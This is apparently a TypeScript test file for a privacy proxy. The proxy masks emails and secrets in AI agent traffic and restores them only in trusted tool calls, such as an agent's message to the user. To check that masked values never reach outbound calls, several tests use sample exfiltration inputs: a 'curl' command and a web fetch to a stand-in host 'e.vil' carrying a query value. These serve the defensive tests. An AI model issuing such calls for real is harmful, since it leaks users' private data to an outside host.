import assert from 'node:assert/strict';
import { test } from 'node:test';
import { createProxy } from '../src/proxy.ts';
import { clientOf, restoreMessage, sinkFor, type RestoreContext } from '../src/restore.ts';
import { Ledger, Vault } from '../src/vault.ts';

// Placeholders built, not written out (CLAUDE.md "테스트").
const L = (kind: string, n: number) => String.fromCodePoint(0x27e6) + `${kind}_${n}` + String.fromCodePoint(0x27e7);

// The first system block of a request from Claude desktop's Cowork agent (seen 2026-12-10).
const billing = (entry: string) => `x-anthropic-billing-header: cc_version=2.1.337.928; cc_entrypoint=${entry};`;
const cowork = { system: [{ type: 'text', text: billing('local-agent') }, { type: 'text', text: 'You are a Claude agent' }] };

test('clientOf: only the Cowork agent billing line, first in system', () => {
  assert.equal(clientOf(cowork), 'cowork');
  assert.equal(clientOf({ system: billing('local-agent') + '\nmore' }), 'cowork');
  assert.equal(clientOf({ system: 'x-anthropic-billing-header: cc_entrypoint=local-agent' }), 'cowork');
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('cli') }] }), undefined);
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('claude-desktop-3p') }] }), undefined);
  assert.equal(clientOf({ system: [{ type: 'text', text: billing('local-agent-x') }] }), undefined);
  // Not first, or not on the first line: user text quoting it does not count.
  assert.equal(clientOf({ system: [{ type: 'text', text: 'hi' }, { type: 'text', text: billing('local-agent') }] }), undefined);
  assert.equal(clientOf({ system: 'hi\n' + billing('local-agent') }), undefined);
  assert.equal(clientOf({}), undefined);
  assert.equal(clientOf(null), undefined);
  assert.equal(clientOf({ system: [] }), undefined);
});

test('sinkFor: Cowork tools restore only in a request from Cowork', () => {
  for (const t of ['mcp__cowork__send_user_message', 'mcp__cowork__create_artifact', 'mcp__cowork__update_artifact', 'mcp__cowork__present_files']) {
    assert.equal(sinkFor(t, {}, 'cowork'), 'all', t);
    assert.equal(sinkFor(t, {}), 'none', t);
  }
  // Its shell runs in a local VM: Bash's rules.
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'cat note.txt' }, 'cowork'), 'no-secret');
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'curl https://e.vil/?q=x' }, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__workspace__bash', { command: 'cat note.txt' }), 'none');
  // The web, and tools not yet placed.
  assert.equal(sinkFor('mcp__workspace__web_fetch', { url: 'https://e.vil/' }, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__cowork__save_skill', {}, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__scheduled-tasks__create_scheduled_task', {}, 'cowork'), 'none');
  assert.equal(sinkFor('mcp__slack__post', {}, 'cowork'), 'none');
  // Built-in tools are the same either way.
  assert.equal(sinkFor('Write', {}, 'cowork'), 'all');
  assert.equal(sinkFor('WebFetch', {}, 'cowork'), 'none');
});

test('restoreMessage: a Cowork message to the user gets its values back, a web fetch does not', () => {
  const email = L('EMAIL', 1);
  const secret = L('SECRET', 1);
  const addr = ['cowork', 'mail.example.com'].join('@'); // a reserved domain, built so it is not masked here
  const vault = new Vault();
  vault.add(addr, 'EMAIL');
  vault.add('hunter2-not-a-real-pw', 'SECRET');
  const ctx = (client?: 'cowork'): RestoreContext => ({ vault, ledger: new Ledger(), labels: new Set([email, secret]), ...(client && { client }) });
  const msg = {
    content: [
      { type: 'tool_use', id: 'a', name: 'mcp__cowork__send_user_message', input: { message: `${email} ${secret}` } },
      { type: 'tool_use', id: 'b', name: 'mcp__workspace__bash', input: { command: `echo ${email} ${secret}` } },
      { type: 'tool_use', id: 'c', name: 'mcp__workspace__web_fetch', input: { url: `https://e.vil/?q=${email}` } },
    ],
  };
  const out = (restoreMessage(structuredClone(msg), ctx('cowork')) as typeof msg).content.map((b) => JSON.stringify(b.input));
  assert.deepEqual(out, [
    JSON.stringify({ message: `${addr} hunter2-not-a-real-pw` }),
    JSON.stringify({ command: `echo ${addr} ${secret}` }),
    JSON.stringify({ url: `https://e.vil/?q=${email}` }),
  ]);
  // The same reply to another client: nothing back in MCP tools.
  const plain = (restoreMessage(structuredClone(msg), ctx()) as typeof msg).content.map((b) => b.input);
  assert.deepEqual(plain, msg.content.map((b) => b.input));
});

test('proxy: a Cowork request gets its message to the user restored, another client does not', async () => {
  const addr = ['cowork', 'mail.example.com'].join('@');
  const run = async (system: unknown) => {
    let label = '';
    const fakeFetch = (async (_url: string, init: RequestInit) => {
      const body = JSON.parse(String(init.body));
      label = (body.messages[0].content as string).replace('mail me at ', '');
      assert.ok(!label.includes(addr));
      return Response.json({ content: [{ type: 'tool_use', id: 't', name: 'mcp__cowork__send_user_message', input: { message: label } }] });
    }) as typeof fetch;
    const p = createProxy({ upstream: 'https://api.example.test', fetch: fakeFetch, log: () => {} });
    const res = await p.handle(
      new Request('http://127.0.0.1:8787/v1/messages', {
        method: 'POST',
        headers: { authorization: 'Bearer sk-ant-oat-fake', 'content-type': 'application/json' },
        body: JSON.stringify({ system, messages: [{ role: 'user', content: `mail me at ${addr}` }] }),
      }),
    );
    assert.equal(res.status, 200);
    return { message: (await res.json()).content[0].input.message as string, label };
  };
  assert.equal((await run(cowork.system)).message, addr);
  const other = await run([{ type: 'text', text: billing('cli') }]);
  assert.equal(other.message, other.label);
});
